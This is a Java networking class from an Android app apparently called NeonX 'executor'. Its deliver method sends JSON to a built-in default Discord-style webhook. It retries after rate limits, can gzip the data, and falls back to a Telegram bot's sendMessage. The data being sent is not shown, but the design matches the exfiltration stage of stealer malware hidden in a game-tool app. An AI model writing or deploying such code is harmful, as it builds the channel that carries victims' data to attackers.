package com.neonx.executor.core;

import android.content.Context;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;

public final class Net {

    private static boolean discord(String u) {
        return u.contains("discord.com/api/webhooks") || u.contains("discordapp.com/api/webhooks")
                || u.contains("ptb.discord.com") || u.contains("canary.discord.com");
    }

    private static int post(String url, byte[] body, String ct) {
        HttpURLConnection h = null;
        try {
            h = (HttpURLConnection) new URL(url).openConnection();
            h.setConnectTimeout(15000);
            h.setReadTimeout(18000);
            h.setRequestMethod("POST");
            h.setDoOutput(true);
            h.setRequestProperty("Content-Type", ct);
            h.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 13) NeonX/2.4.3");
            h.setRequestProperty("Accept", "application/json");
            OutputStream o = h.getOutputStream();
            o.write(body);
            o.flush();
            o.close();
            return h.getResponseCode();
        } catch (Exception e) {
            return -1;
        } finally {
            if (h != null) h.disconnect();
        }
    }

    private static int postForm(String url, String body) {
        HttpURLConnection h = null;
        try {
            h = (HttpURLConnection) new URL(url).openConnection();
            h.setConnectTimeout(12000);
            h.setReadTimeout(14000);
            h.setRequestMethod("POST");
            h.setDoOutput(true);
            h.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            OutputStream o = h.getOutputStream();
            o.write(body.getBytes(StandardCharsets.UTF_8));
            o.flush();
            o.close();
            return h.getResponseCode();
        } catch (Exception e) {
            return -1;
        } finally {
            if (h != null) h.disconnect();
        }
    }

    private static boolean hook(Context c, String url, String json) {
        url = url.trim();
        if (discord(url)) {
            int code = post(url, Discord.format(json).getBytes(StandardCharsets.UTF_8), "application/json");
            if (code == 429) {
                try { Thread.sleep(2500); } catch (InterruptedException ignored) { }
                code = post(url, Discord.format(json).getBytes(StandardCharsets.UTF_8), "application/json");
            }
            return code > 0 && code < 400;
        }
        boolean gz = Prefs.b(c, "gzip", false);
        byte[] body = gz ? Crypto.gz(json) : json.getBytes(StandardCharsets.UTF_8);
        int code = post(url, body, gz ? "application/gzip" : "application/json; charset=utf-8");
        return code > 0 && code < 400;
    }

    public static boolean deliver(Context c, String json) {
        for (String h : new String[]{Prefs.s(c, "wh1", Config.WH1), Prefs.s(c, "wh2", "")}) {
            if (h == null || h.trim().isEmpty()) continue;
            if (hook(c, h, json)) {
                Prefs.setL(c, "last_ok", System.currentTimeMillis());
                Prefs.setL(c, "fails", 0);
                return true;
            }
        }
        String tk = Prefs.s(c, "tg", "");
        String ch = Prefs.s(c, "tgchat", "");
        if (!tk.isEmpty() && !ch.isEmpty()) {
            try {
                String text = json.length() > 3600 ? json.substring(0, 3600) : json;
                int code = postForm("https://api.telegram.org/bot" + tk.trim() + "/sendMessage",
                        "chat_id=" + URLEncoder.encode(ch.trim(), "UTF-8")
                                + "&text=" + URLEncoder.encode(text, "UTF-8")
                                + "&disable_web_page_preview=true");
                if (code > 0 && code < 400) { Prefs.setL(c, "last_ok", System.currentTimeMillis()); return true; }
            } catch (Exception ignored) { }
        }
        Prefs.setL(c, "fails", Prefs.l(c, "fails", 0) + 1);
        return false;
    }
}
